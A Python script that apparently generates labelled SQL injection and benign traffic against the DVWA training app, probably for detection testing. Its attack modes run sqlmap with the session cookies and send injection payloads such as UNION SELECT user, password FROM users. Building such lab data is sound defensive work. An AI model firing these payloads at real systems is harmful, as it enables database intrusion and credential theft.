#!/usr/bin/env python3
"""T1190 DVWA SQLi lab generator (lab hosts only)."""
import os, sys, subprocess, time
sys.path.insert(0, "/lab")
import dvwa
MODE = os.environ.get("MODE", "attack")
time.sleep(2)
s = dvwa.session()
B = dvwa.BASE + "/vulnerabilities/sqli/"
s.get(B)
if MODE == "attack":
    ck = "; ".join("%s=%s" % (c.name, c.value) for c in s.cookies if c.name in ("PHPSESSID", "security"))
    rc = subprocess.call(["sqlmap", "-u", B + "?id=1&Submit=Submit", "--cookie=" + ck, "--batch", "--technique=BEU",
                          "--banner", "--current-user", "--flush-session", "-v", "0", "--disable-coloring"])
    print("sqlmap exit", rc)
elif MODE == "attack-manual":
    for p in ["1'", "1' OR '1'='1", "1' UNION SELECT user, password FROM users#", "%' OR 1=1 #"]:
        s.get(B, params={"id": p, "Submit": "Submit"}); time.sleep(0.5)
    for p in ["1' OR '1'='1", "1' UNION SELECT user, password FROM users#"]:
        s.post(B, data={"id": p, "Submit": "Submit"}); time.sleep(0.5)
elif MODE == "benign":
    for i in range(1, 6):
        s.get(B, params={"id": str(i), "Submit": "Submit"}); time.sleep(0.4)
    for i in (2, 4):
        s.post(B, data={"id": str(i), "Submit": "Submit"}); time.sleep(0.4)
    s.get(dvwa.BASE + "/index.php", params={"q": "union station select menu"})
    s.get(dvwa.BASE + "/instructions.php"); s.get(dvwa.BASE + "/about.php")
else:
    sys.exit("unknown mode " + MODE)
print("done", MODE)
